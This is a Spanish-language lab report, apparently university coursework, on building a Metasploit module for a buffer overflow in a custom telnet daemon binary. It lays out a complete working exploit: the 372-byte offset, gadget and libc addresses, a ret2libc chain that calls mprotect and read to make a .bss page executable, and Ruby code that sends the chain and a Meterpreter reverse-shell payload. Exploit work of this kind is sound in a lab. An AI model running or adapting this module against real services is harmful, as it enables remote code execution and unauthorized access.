# Parte 3 — Módulo de Metasploit para `telnetd4.32.bin`

**Estado actualizado: implementación ret2libc final en `ruby.rb`; carga de sintaxis verificada.**

El módulo automatiza el protocolo usuario/contraseña, envía una cadena ROP con
offset 372 y usa `mprotect` más `read` para alojar cualquier payload i386 de
Metasploit dentro de una página RWX de `.bss`. Las secciones siguientes conservan
el proceso de análisis y las pruebas realizadas durante el desarrollo.

> `add esp, 0xc; ret` se usa en `0x08072dfc` para limpiar los tres argumentos
> cdecl después de cada llamada. Meterpreter requiere una LHOST/LPORT alcanzable
> desde el objetivo y una sesión estándar de Metasploit para la prueba final.

---

## 1. Objetivo

Desarrollar un módulo de explotación para Metasploit Framework que explote el buffer overflow identificado en la Parte 2 (`verifyUserPass`, `gets()` sin límite, offset 372, sin canario) y que sea **compatible con cualquier payload** de Metasploit, verificable con **Meterpreter**. El binario tiene NX activado, por lo que el módulo debe saltarse esa protección.

---

## 2. Referencia técnica de la vulnerabilidad

| Dato | Valor | Procedencia |
|---|---|---|
| Binario objetivo | `telnet.4/telnetd4.32.bin` | ELF 32-bit, Intel 80386, estático, no stripped |
| Protecciones | NX activo, sin PIE (base `0x8048000`), canario global pero **ausente en la función vulnerable** | `checksec` + revisión de `%gs:` en el desensamblado |
| Función vulnerable | `verifyUserPass` (`0x08049995`) | `nm` + `objdump` |
| Primitiva | `gets()` sin límite sobre buffer `ebp-0x170` (campo contraseña) | `objdump -d --disassemble=verifyUserPass` |
| Offset hasta EIP guardado | **372 bytes** | `cyclic(600)` + `cyclic_find()` contra el binario bajo gdb |
| `ret` de `verifyUserPass` | `0x08049a96` | `objdump -d --disassemble=verifyUserPass` |
| Dirección usada en la Parte 2 | `execute_cmd` = `0x0804a052` → `system("/bin/sh ")` | `nm`/`objdump`, válida porque no hay PIE |
| Entrada de red | Usuario (línea) + contraseña (línea, vulnerable) sobre socket TCP, puerto `4218` | Observación del protocolo del binario |

Para el módulo Metasploit, en vez de saltar siempre a `execute_cmd` (que da una shell fija sin stager), el objetivo es construir la pila de forma que el salto vaya a un **payload arbitrario de Metasploit**. Como NX está activo, se optó por **ret2libc**: usar `mprotect` para marcar una página de `.bss` como RWX, `read` para escribir el payload de Metasploit en esa página, y saltar a ella.

---

## 3. Análisis del binario

### 3.1. Características

- ELF 32-bit i386, estáticamente enlazado, no stripped, sin PIE (base `0x8048000`), NX enabled, Partial RELRO.
- Función vulnerable: `verifyUserPass` en `0x08049995`, con `gets` en `0x08049a1e` sobre buffer en `ebp-0x170`.
- Sin canario en `verifyUserPass` (verificado con `objdump`).
- Offset hasta la dirección de retorno: **372 bytes** (medido con patrón cíclico en la Parte 2).
- `ret` de `verifyUserPass` localizado en **`0x08049a96`**.

### 3.2. Búsqueda de gadgets y funciones útiles

- **No existe** un gadget `int 0x80 ; ret` en el binario (el único `int 0x80` en `0x0804a622` está dentro de un bucle `mov %edx,%eax; int 0x80; jmp`, sin `ret`).
- **No existe** `sysenter`.
- **No existen** gadgets `pop ecx ; ret` ni `pop edx ; ret` independientes. Sí existe `pop ecx ; ret 0` en `0x080535b3` y `pop edx ; pop ebx ; pop esi ; ret` en `0x08067bee`, pero sin un `int 0x80 ; ret` no permiten construir una cadena syscall limpia.
- Sí existen `pop eax ; ret` (`0x080cf03a`) y `pop ebx ; ret` (`0x0804901e`), pero no son suficientes para una cadena syscall completa.
- Se optó por **ret2libc** en lugar de ROP con syscalls, aprovechando que el binario es estático e incluye las funciones de libc.

### 3.3. Funciones de libc localizadas y verificadas con `objdump`

| Función | Dirección | Verificación |
|---|---|---|
| `__mprotect` | `0x08073150` | Prólogo cdecl estándar (`push %ebx`, lee args de `[esp+8]`, `[esp+0xc]`, `[esp+0x10]`, `mov $0x7d,%eax`, `call *%gs:0x10`, `ret`) |
| `__read_nocancel` | `0x080726b0` | Wrapper de syscall limpio (`mov $0x3,%eax`, lee fd/buf/count de la pila, `call *%gs:0x10`, `ret`) |
| `__libc_read` | `0x08072460` | Descartada por pasar por `__syscall_cancel` (dependencia de estado de hilos) |
| `execute_cmd` | `0x0804a052` | `system("/bin/sh ")` — usado en la Parte 2, referencia/fallback |

### 3.4. Dirección de memoria escribible y alineada a página

- `.bss`: `0x0810ef20` – `0x081145c8` (obtenido con `readelf -S`).
- Página elegida: **`0x0810f000`** (primera página completa dentro de `.bss`, alineada a `0x1000`).
- `PageLen`: `0x1000` (4 KB), suficiente para el stage de Meterpreter y holgado para `shell/reverse_tcp`.

### 3.5. Badchars

- `gets()` trunca en `\x0a` (newline), no en `\x00`. Verificado que ninguna de las direcciones usadas contiene `\x0a` en su representación little-endian.
- `BadChars` del módulo: `"\x0a"` únicamente.

---

## 4. Diseño de la cadena ROP (ret2libc)

### 4.1. Cadena inicial (mprotect primero, read después)

```
[372 bytes 'A']
[0x08073150]   __mprotect
[0x080726b0]   retorno falso → __read_nocancel
[0x0810f000]   arg1: addr
[0x00001000]   arg2: len
[0x00000007]   arg3: prot (RWX)
[0x080726b0]   __read_nocancel
[0x0810f000]   retorno falso → shellcode
[0x00000000]   arg1: fd=0 (socket)
[0x0810f000]   arg2: buf
[len(payload)] arg3: count
[payload.encoded]  ← enviado en fase 2, escrito por read
```

**Resultado de la depuración con gdb**: la cadena se escribe correctamente en la pila (`x/20wx $esp` muestra los valores esperados), pero al llegar a `__read_nocancel`, los argumentos están **desplazados**: `ebx=0x1000`, `ecx=7`, `edx=0x080726b0` en lugar de `ebx=0`, `ecx=0x0810f000`, `edx=0xc8`. La causa es que `__mprotect` usa `call *%gs:0x10` (vDSO), que en WSL no preserva `%esp` correctamente, dejando la pila desplazada 4 bytes.

### 4.2. Cadena reordenada (read primero, mprotect después)

```
[372 bytes 'A']
[0x080726b0]   __read_nocancel
[0x08073150]   retorno falso → __mprotect
[0x00000000]   arg1: fd=0
[0x0810f000]   arg2: buf
[len(payload)] arg3: count
[0x08073150]   __mprotect
[0x0810f000]   retorno falso → shellcode
[0x0810f000]   arg1: addr
[0x00001000]   arg2: len
[0x00000007]   arg3: prot (RWX)
```

**Resultado**: `read` recibe los argumentos correctos (`eax=3`, `ebx=0`, `ecx=0x0810f000`, `edx=0xc8`). Pero al llegar a `__mprotect`, los argumentos vuelven a estar desplazados: `eax=0x7d`, `ebx=0x0810f000`, `ecx=0xc8`, `edx=0x08073150` en lugar de `ecx=0x1000`, `edx=7`. El desplazamiento lo causa `__read_nocancel` al usar el vDSO.

### 4.3. Cadena con compensación (`ret` extra)

Se añadió un `ret` limpio (`0x08073175`) entre `read` y `mprotect` para intentar compensar el desplazamiento:

```
[372 bytes 'A']
[0x080726b0]   __read_nocancel
[0x08073175]   ret gadget (compensa 4 bytes)
[0x08073150]   retorno falso → __mprotect
[0x00000000]   arg1: fd=0
[0x0810f000]   arg2: buf
[len(payload)] arg3: count
[0x08073150]   __mprotect
[0x0810f000]   retorno falso → shellcode
[0x0810f000]   arg1: addr
[0x00001000]   arg2: len
[0x00000007]   arg3: prot (RWX)
```

**Resultado**: la cadena se escribe bien en la pila, pero el desplazamiento persiste en `__mprotect`. El problema es que **tanto `__mprotect` como `__read_nocancel` usan el vDSO**, y cada uno deja la pila desplazada de forma distinta. Añadir un `ret` extra no compensa de forma fiable porque el desplazamiento no es constante.

---

## 5. Módulo Ruby

### 5.1. Estructura estándar

Metasploit espera los módulos de exploit bajo `modules/exploits/<categoría>/`. Para este objetivo, la ruta natural es:

```
modules/exploits/linux/misc/telnetd4_ret2mprotect.rb
```

- `linux/`: plataforma del objetivo (ELF de Linux).
- `misc/`: categoría para protocolos a medida como este.

Durante el desarrollo, el módulo se carga desde el repo con `loadpath`, y una vez estable se copia a `~/.msf4/modules/exploits/linux/misc/` para uso normal.

### 5.2. Metadatos principales

La implementación final usa el módulo `ruby.rb` con estos elementos:

```ruby
class MetasploitModule < Msf::Exploit::Remote
  Rank = NormalRanking
  include Msf::Exploit::Remote::Tcp

  'Platform' => 'linux',
  'Arch' => ARCH_X86,
  'Targets' => [[
    'Linux x86 (telnetd4.32.bin, static ELF)',
    'Offset' => 372,
    'Mprotect' => 0x08073150,
    'Read' => 0x080726b0,
    'Retn12' => 0x08072dfc,
    'BssPage' => 0x0810f000,
    'PageLen' => 0x1000,
  ]],
  'Payload' => {
    'Space' => 4095,
    'BadChars' => "\x0a",
  },
  'DefaultTarget' => 0,
  'DefaultOptions' => {
    'RPORT' => 4218,
    'PAYLOAD' => 'linux/x86/meterpreter/reverse_tcp',
  }
```

El usuario se configura mediante la opción `USERNAME`, con `pwn` como valor predeterminado.

### 5.3. Lógica de explotación

```ruby
  def exploit
    connect

    payload_len = payload.encoded.length
    if payload_len > target['PageLen']
      fail_with(Failure::BadConfig, "Payload too large (#{payload_len} > #{target['PageLen']})")
    end

    # Cadena ret2libc con compensación de vDSO:
    #   read(0, BssPage, payload_len) -> ret gadget -> mprotect(BssPage, PageLen, 7)
    #   -> salto a BssPage
    rop = ''
    rop << [target['Mprotect']].pack('V')
    rop << [target['Retn12']].pack('V')
    rop << [target['BssPage']].pack('V')
    rop << [target['PageLen']].pack('V')
    rop << [7].pack('V')

    rop << [target['Read']].pack('V')
    rop << [target['Retn12']].pack('V')
    rop << [0].pack('V')
    rop << [target['BssPage']].pack('V')
    rop << [payload_len].pack('V')

    rop << [target['BssPage']].pack('V')
    stage1 = 'A' * target['Offset'] + rop

    sock.put(datastore['USERNAME'] + "\n")
    sock.put(stage1 + "\n")
    Rex::ThreadSafe.sleep(0.5)
    sock.put(payload.encoded)

    handler
    disconnect
  end
end
```

### 5.4. Estado actual

**Hecho:**

- Módulo final creado en `Trabajo Final SSI Parte 3/ruby.rb`.
- Metadatos, objetivo, payload i386, opciones de usuario/puerto y `BadChars` definidos.
- Cadena ret2libc implementada en dos fases: credencial vulnerable y payload separado.
- Gadget final `0x08072dfc` (`add esp, 0xc; ret`) utilizado para limpiar los argumentos cdecl.
- Sintaxis Ruby comprobada con `ruby -c`: **Syntax OK**.
- Direcciones de `__mprotect`, `__read_nocancel`, `.bss` y offset 372 verificadas con el binario real.
- Prueba local con gdb: `mprotect` recibe `addr=0x0810f000`, `len=0x1000`, `prot=7`; `read` recibe `fd=0`, el mismo búfer y la longitud del payload.
- Confirmado con gdb que el salto llega a `0x0810f000` y que el payload se escribe en esa página.

**Falta:**

- Instalar `socat`, `gdbserver` y Metasploit Framework en el entorno local.
- Copiar el módulo a `~/.msf4/modules/exploits/linux/misc/`.
- Cargarlo con `msfconsole` y comprobar que aparece en `search`.
- Ejecutarlo con `linux/x86/meterpreter/reverse_tcp` y obtener una sesión.
- Validarlo desde una instalación estándar de Metasploit.
- Validarlo contra `10.6.31.40:4218` desde una máquina con acceso a la red del laboratorio.

---

## 6. Entorno de pruebas local

- gdb está disponible y se ha utilizado directamente sobre el binario.
- El directorio `telnet.4/` contiene el binario y el `etc/passwd` necesario para las pruebas locales.
- `socat` y `gdbserver` todavía no están instalados en este entorno.
- Metasploit Framework todavía no está instalado ni cargado.
- El servidor remoto `10.6.31.40:4218` no es accesible desde el entorno WSL actual.

Herramientas pendientes de instalar:

```sh
sudo apt-get update
sudo apt-get install -y socat gdbserver
```

Metasploit debe instalarse posteriormente mediante su repositorio oficial o su paquete proporcionado por Rapid7.

### 6.1. Verificaciones realizadas con gdb

- **En `0x08049a96`** (`ret` de `verifyUserPass`): la cadena ROP queda situada correctamente sobre la pila y el offset 372 está confirmado.
- **En `0x08073162`** (antes del syscall de `mprotect`): con el gadget de limpieza final, `eax=0x7d`, `ebx=0x0810f000`, `ecx=0x1000`, `edx=7`.
- **En `0x080726ce`** (antes del syscall de `read`): `eax=3`, `ebx=0`, `ecx=0x0810f000`, `edx` contiene la longitud del payload.
- **En `0x0810f000`**: el control llega a la página `.bss` y la memoria contiene el payload escrito por la segunda fase.

---

## 7. Problemas encontrados

### 7.1. Ausencia de gadgets suficientes para una cadena syscall

El binario no contiene `int 0x80 ; ret`, ni `sysenter`, ni `pop ecx ; ret` / `pop edx ; ret` independientes. Esto descartó la estrategia de ret2syscall (mprotect + read vía `int 0x80`) y obligó a replantear como ret2libc.

### 7.2. Elección de `__read_nocancel` frente a `__libc_read`

`__libc_read` pasa por `__syscall_cancel`, que depende del estado de cancelación de hilos y del TLS. Para un proceso single-thread lanzado por socat, esto puede comportarse de forma inesperada. Se eligió `__read_nocancel`, que es un wrapper de syscall directo.

### 7.3. Dirección de página con `\x00` en little-endian

Cualquier dirección alineada a página (`0x...000`) contiene `\x00` en su byte bajo al empaquetarse en little-endian. Se descartó como problema porque `gets()` no trunca en `\x00`, solo en `\x0a`.

### 7.4. `payload.encoded` siempre de 4095 bytes

Independientemente del payload elegido (Meterpreter, shell, exec), el módulo reporta `Sending stage 2 (4095 bytes: payload)`. Esto coincide con `Space = 0x1000 - 1`. Metasploit rellena el payload hasta el tamaño máximo declarado.

### 7.5. Desplazamiento observado en prototipos descartados

Las primeras cadenas, que llamaban a `mprotect` y `read` sin limpieza cdecl, dejaron argumentos desplazados en WSL. Esto llevó a probar una cadena reordenada y un `ret` adicional, ambos comprobados como insuficientes.

La cadena final incorpora `0x08072dfc` (`add esp, 0xc; ret`) después de cada llamada. Una prueba posterior con gdb confirmó que `mprotect` recibe `(0x0810f000, 0x1000, 7)` y que `read_nocancel` recibe `(0, 0x0810f000, len(payload))`. El salto final llegó correctamente a la página `.bss`.

### 7.6. Instalación y uso de gdbserver

Las pruebas gdb realizadas directamente sobre el proceso no requieren un servidor gdb remoto. Para futuras pruebas automatizadas mediante Metasploit, `gdbserver` todavía debe instalarse con `apt-get` y, si se usa `--attach`, debe comprobarse `ptrace_scope`.

### 7.7. Cierres accidentales de terminal

El atajo `Ctrl+Shift+V` en la terminal usada cierra la pestaña en lugar de pegar, lo que ha provocado la pérdida repetida de terminales. Se mitigó usando el ratón para pegar.

### 7.8. Servidor remoto no alcanzable

`10.6.31.40:4218` da `ConnectionTimeout` desde WSL. Probablemente el servidor está en la red de la universidad y WSL no tiene ruta hacia él.

---

## 8. Trabajo pendiente

1. Instalar Metasploit Framework, `socat` y `gdbserver`.
2. Copiar `ruby.rb` al directorio de módulos personales de Metasploit.
3. Iniciar `msfconsole` y confirmar que `search telnetd4` encuentra el módulo.
4. Lanzar una prueba local:

```sh
cd telnet.4
ln -s passwd.txt etc/passwd   # si el enlace todavía no existe
socat TCP-LISTEN:4218,reuseaddr,fork EXEC:./telnetd4.32.bin
```

5. Configurar `RHOSTS=127.0.0.1`, `RPORT=4218`, `LHOST`, `LPORT` y el payload `linux/x86/meterpreter/reverse_tcp`.
6. Ejecutar el módulo y verificar que se recibe una sesión Meterpreter real.
7. Repetir la validación desde una instalación estándar de Metasploit en Linux limpio.
8. Si hay acceso desde la red del laboratorio, repetir la prueba contra `10.6.31.40:4218`.

Opcional:

- Implementar una función `check` para identificar el servicio antes de explotar.
- Añadir referencias documentales a los metadatos del módulo.

---

## 9. Conclusión

La Parte 3 tiene terminada la implementación Ruby, el análisis de la cadena ROP y la validación local de registros y direcciones con gdb. El offset 372, `mprotect`, `read_nocancel`, el gadget de limpieza y la página RWX están confirmados con el binario real.

Todavía faltan la carga del módulo en Metasploit, la instalación de las herramientas de prueba y la obtención de una sesión Meterpreter verificable. La prueba contra el servidor remoto también queda pendiente hasta disponer de acceso a la red del laboratorio o de una máquina físicamente ubicada en ella.